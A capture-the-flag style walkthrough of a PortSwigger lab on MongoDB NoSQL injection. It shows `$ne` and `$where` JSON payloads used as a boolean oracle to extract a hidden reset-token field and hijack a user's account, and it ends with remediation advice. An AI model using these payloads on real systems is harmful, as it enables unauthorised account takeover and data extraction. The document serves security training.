# Lab: Exploiting NoSQL Operator Injection to Extract Unknown Fields

**Category:** NoSQL Injection
**Difficulty:** Practitioner
**Lab link:** [Exploiting NoSQL operator injection to extract unknown fields](https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-unknown-fields)

## Overview

The login endpoint is vulnerable to MongoDB operator injection via `$where`. Carlos's account is locked and has an unknown field (`resetPwdToken`) added to the user document when a password reset is requested. By injecting `$where` expressions, the field name and its value can be extracted character by character, then used to reset carlos's password.

## Key Concepts

- **`$where` operator injection:** Injecting `"$where": "..."` as an extra key in the JSON login body causes MongoDB to evaluate arbitrary JavaScript against each user document.
- **Boolean oracle:** The response differs based on whether the JS condition is true:
  - `"Account locked"` → condition is true (user found)
  - `"Invalid username or password"` → condition is false (no user matched)
- **Unknown field discovery:** `Object.keys(this)[N].match('^.{pos}char.*')` extracts field names at a given index, one character at a time.
- **Value extraction:** `this.fieldName.match('^.{pos}char.*')` extracts the value of any field.
- **`&&` encoded as `%26%26`:** In URL parameters `&` is a separator, but in JSON bodies it passes through fine.

## Attack Flow

### Step 1 — Trigger account lock + generate reset token

Log in with `{"username": "carlos", "password": {"$ne": "invalid"}}` → "Account locked" confirms `$ne` works.

Then go to `/forgot-password` and submit `carlos`. This adds a `resetPwdToken` field to carlos's user document in MongoDB.

### Step 2 — Confirm `$where` works

```json
{"username": "carlos", "password": {"$ne": "invalid"}, "$where": "1"}
```
→ "Account locked"

```json
{"username": "carlos", "password": {"$ne": "invalid"}, "$where": "0"}
```
→ "Invalid username or password"

### Step 3 — Discover the unknown field name

Iterate over `Object.keys(this)` by index. Known fields occupy indices 0–3 (`_id`, `username`, `password`, `email`). The unknown field is at index 4:

```json
{"username": "carlos", "password": {"$ne": "invalid"}, "$where": "Object.keys(this)[4].match('^.{0}r.*')"}
```

Extract character by character → field name: `resetPwdToken`

### Step 4 — Confirm field name on `/forgot-password`

```
GET /forgot-password?resetPwdToken=invalid
```

→ "Invalid token" confirms this is the correct field and endpoint.

### Step 5 — Extract the token value

```json
{"username": "carlos", "password": {"$ne": "invalid"}, "$where": "this.resetPwdToken.match('^.{0}f.*')"}
```

Brute-force each character → token: `bca3e3a6566edc88` (example; randomised per instance)

### Step 6 — Reset carlos's password

```
GET /forgot-password?resetPwdToken=<TOKEN>
```

Submit the password change form with the new password, then log in as carlos.

## Remediation

- Never pass raw user JSON directly into MongoDB query objects — strip unknown keys.
- Reject `$where` and other operator keys at input validation.
- Use an ODM with strict schema validation that ignores undeclared keys.
